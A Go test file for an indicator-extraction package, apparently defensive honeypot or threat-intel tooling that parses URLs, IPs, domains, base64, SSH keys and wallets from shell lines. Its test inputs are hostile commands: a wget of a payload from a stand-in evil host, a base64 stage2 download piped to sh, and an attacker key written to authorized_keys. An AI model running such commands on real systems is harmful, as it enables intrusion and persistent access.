package loot

import (
	"encoding/base64"
	"strings"
	"testing"
)

func TestExtract(t *testing.T) {
	line := `wget http://evil.example.com/payload.sh -O /tmp/x; curl http://1.2.3.4:8080/a; echo aGVsbG8gd29ybGQgdGhpcyBpcyBhIHRlc3Q= | base64 -d`
	arts := Extract(line)
	counts := map[string][]string{}
	for _, a := range arts {
		counts[a.Type] = append(counts[a.Type], a.Value)
	}
	if len(counts["url"]) != 2 {
		t.Fatalf("urls = %v", counts["url"])
	}
	if len(counts["ip"]) != 1 || counts["ip"][0] != "1.2.3.4" {
		t.Fatalf("ips = %v", counts["ip"])
	}
	if len(counts["domain"]) != 1 || counts["domain"][0] != "evil.example.com" {
		t.Fatalf("domains = %v", counts["domain"])
	}
	if len(counts["base64"]) != 1 {
		t.Fatalf("base64 = %v", counts["base64"])
	}
}

func TestExtractKeysWalletsAndDecodedURLs(t *testing.T) {
	b64 := base64.StdEncoding.EncodeToString([]byte("wget http://decoded.example.net/stage2.sh"))
	line := `echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyMockKeyMockKeyMockKeyMockKeyMockKeyMockKey operator@x" > .ssh/authorized_keys; echo ` + b64 + ` | base64 -d | sh; echo 1BoatSLRHtKNngkdXEeobR76b53LETtpyT`
	arts := Extract(line)
	got := map[string]string{}
	for _, a := range arts {
		got[a.Type+":"+a.Value] = a.Context
	}
	var hasKey, hasWallet, hasDecodedURL bool
	for k := range got {
		if strings.HasPrefix(k, "ssh_key:ssh-ed25519 ") {
			hasKey = true
		}
		if k == "wallet:1BoatSLRHtKNngkdXEeobR76b53LETtpyT" {
			hasWallet = true
		}
		if k == "url:http://decoded.example.net/stage2.sh" {
			hasDecodedURL = true
		}
	}
	if !hasKey || !hasWallet || !hasDecodedURL {
		t.Fatalf("missing artifact: key=%v wallet=%v decodedURL=%v all=%v", hasKey, hasWallet, hasDecodedURL, arts)
	}
}

func TestExtractSkipsInvalidIPAndDeduplicates(t *testing.T) {
	arts := Extract("echo 999.1.1.1 http://a.com http://a.com")
	if len(arts) != 2 || arts[0].Type != "url" || arts[0].Value != "http://a.com" || arts[1].Type != "domain" || arts[1].Value != "a.com" {
		t.Fatalf("artifacts = %+v", arts)
	}
}
